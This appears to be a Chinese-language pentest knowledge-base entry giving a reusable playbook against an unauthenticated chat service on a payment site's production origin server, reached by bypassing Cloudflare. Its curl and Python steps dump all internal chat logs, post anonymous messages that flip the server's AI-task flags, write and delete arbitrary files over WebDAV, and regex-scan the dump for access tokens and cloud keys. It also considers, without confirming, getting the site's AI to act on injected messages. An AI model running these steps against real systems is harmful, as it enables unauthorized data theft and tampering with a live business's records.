# indus-chat /ui-preview 生产源站实例零鉴权：全量导出 + 匿名写操纵待办状态

> 实例：某支付/会员站真实源站 `<ORIGIN_IP>`（绕 Cloudflare 直连；finding_id=3429 / task#237，severity high）
> 姊妹条目（同一子系统，不同面，勿重复手搓）：
> - 读侧接口清单与 autoindex：kb#28753
> - 写侧 say/alert/reply 全量：kb#28787
> - WebDAV PUT/DELETE：kb#28788
> **本篇只记「生产实例判别 + 在产证明 + 状态机操纵」，接口细节见上三篇。**

## 前置条件
- 目标为 Indus 系站点的真实源站 IP（可从生产 H5 内联 JS 注释里捞到 `http://<ip>/ui-preview/`）
- 零账号 / 零 Cookie / 零 token；必须 `curl -sk --noproxy '*'` 或 `requests(trust_env=False)` 直连（走代理=SPA 兜底页假阴性）
- 写入会真实污染目标内部协作库。纪律：≤2 条、带唯一标记、不写指令性内容、不删历史消息

## 步骤 0 · 实例判别（最关键，决定后续所有结论）
```bash
SRC=http://<ORIGIN_IP>
curl -s "$SRC/ui-preview/api/log?since=0&limit=1"
```
```json
{"ok":true,"msgs":[...],
 "state":{"last_id":1595,"total":1595,"last_ai":1794522986.9,"now":1794524427,"pending_human":0}}
```
判读：
- `now - last_ai` < 1h ⇒ **在产实例**（本例 1440s / 24 分钟，且拉取过程中 total 由 1593 → 1595 持续增长）
- `now - last_ai` 数天以上 ⇒ 已停摆（本例另一台内部旧实例 total=1631、last_ai≈31 天前）
- 两台 `total/last_ai` 不一致 ⇒ **两套独立 chat.db**，旧实例数据不可外推到新实例

## 步骤 1 · 匿名全量导出
```bash
for s in 0 500 1000 1500; do
  curl -s "$SRC/ui-preview/api/log?since=$s&limit=500" -o log_$s.json
done
python3 - <<'PY'
import json,glob
d={}
for f in glob.glob('log_*.json'):
    for m in json.load(open(f)).get('msgs',[]): d[m['id']]=m
print('unique:',len(d),'id range:',min(d),max(d))
PY
```
本例：200 / 128486B，单页 1043 条，分页合并去重后 1043 条唯一消息（id 1–1595，约 90KB），含 AI 看门狗心跳、运营催办、部署与 DB 路径描述。

## 步骤 2 · ★匿名写并操纵状态机（本篇核心增量）
```bash
MARK="qa-$(date +%s)"
curl -s -X POST "$SRC/ui-preview/api/say" -H 'Content-Type: application/json' \
  -d "{\"who\":\"qa-probe\",\"role\":\"human\",\"text\":\"$MARK\"}"
```
第一次：
```json
{"ok":true,"id":1594,"state":{"last_id":1594,"total":1594,"pending_human":1,"need_ai":false}}
```
第二次（换一个 who/文本）：
```json
{"ok":true,"id":1595,...,"pending_human":2,"need_ai":true,"waiting_s":94.5}
```
回读：
```bash
curl -s "$SRC/ui-preview/api/log?since=1590&limit=20"   # id 1594/1595 原文逐字可见
```
判据：`ok:true` + 自增 `id` + 回读同文 + `pending_human` 递增 / `need_ai` 翻转 ⇒ **真实落库并改变服务端对「真人待回复」的判断与 AI 待办标记**，不是回显伪造。

## 步骤 3 · 匿名任意文件写入/删除（WebDAV，详见 kb#28788）
```bash
F="$SRC/ui-preview/chat/qa-$(date +%s).html"
curl -s -o /dev/null -w '%{http_code}\n' -X PUT -H 'Content-Type: text/html' \
  --data-binary '<html><body>qa-probe</body></html>' "$F"     # 源站 204 / 经 CF 201
curl -s -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' "$F"   # 200 42B text/html 原样
curl -s -o /dev/null -w '%{http_code}\n' -X DELETE "$F"       # 204；随后 GET → 404（必须清理）
```

## 步骤 4 · AI 消费方活性（诚实的阴性，别当成 RCE）
写入一条含校验码的 human 消息后轮询约 6 分钟（`waiting_s` 达 191s）：AI 未回复、`last_ai` 未更新、`need_ai` 保持 true。
⇒ 看门狗心跳在产，但**当前未消费/未执行** human 消息；「匿名写 → 服务端 AI 执行」在执行层面**未证实**，只能标注为推断。

## 步骤 5 · 数据敏感度盘点（不夸大）
对导出文本做正则：`inviteCode` / `orderUuid|cashier` / 11 位手机号 / `accessToken|Bearer` / `AK|SK|AWS` / `1Panel` —— 本例 0 命中，仅命中内部 IP 与 `chat.db` 路径描述。
⇒ 危害集中在「生产内部沟通全量泄露 + 待办状态可被匿名操纵 + 静态目录任意写入」，不要声称拿到业务凭据。

## 判据汇总（三条）
1. `/ui-preview/api/log` 200 且 `state` 含 `total/last_ai`，`now-last_ai` < 1h（在产）；
2. `POST /api/say` 返回 `ok:true` + 自增 `id`，回读同 id 同文，且 `pending_human`/`need_ai` 变化；
3. WebDAV PUT→GET→DELETE 闭环（见 kb#28788）。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 404 / 805B HTML | 打到 SPA 兜底；核对 `/ui-preview/api/...` 大小写与路径 |
| 404 `{"ok":false,"err":"not found"}` | 方法/路径不对（`say` 只收 POST，`reply` 是 GET） |
| 200 但回读看不到新 id | 写进了另一实例/另一库；先比对 `health.db` 与 `total` |
| 401 / 403 | 该环境已补认证，或打的是 CDN 前置而非源站 |
| 000 / 空 body | 没加 `--noproxy '*'`，代理污染 |
| `last_ai` 与当前差很多 | 该实例已停摆，结论只能按历史数据泄露算，不能称在产 |

## 影响与边界
- 生产在产实例 + 零鉴权全量读取 + 可写可删文件 ⇒ high。
- 匿名写会进入运营「待回复」队列并抬 AI 待办标记，属业务逻辑操纵面；本轮只发带标识 probe，未投递任何指令性内容。
- 未证实「写消息 → AI 助手执行服务端变更」；无代码执行、无凭据获取。

## 证伪条件
1. `POST /api/say` 非 200 或回读看不到新 id ⇒ 匿名写不成立（实测 id=1594/1595 可见，已排除）；
2. PUT 后 404 或 GET 不原样回吐 `text/html` ⇒ 文件写入不成立（实测 204/201 + 200/42B，已排除）；
3. 若两台 log 接口 `total/last_ai` 一致 ⇒ 生产与内部是同一份库，本条应降级为重复发现（实测 1595/24min vs 1631/31天，已排除）；
4. 「AI 会消费并执行匿名消息」未证实，不作为成果主张。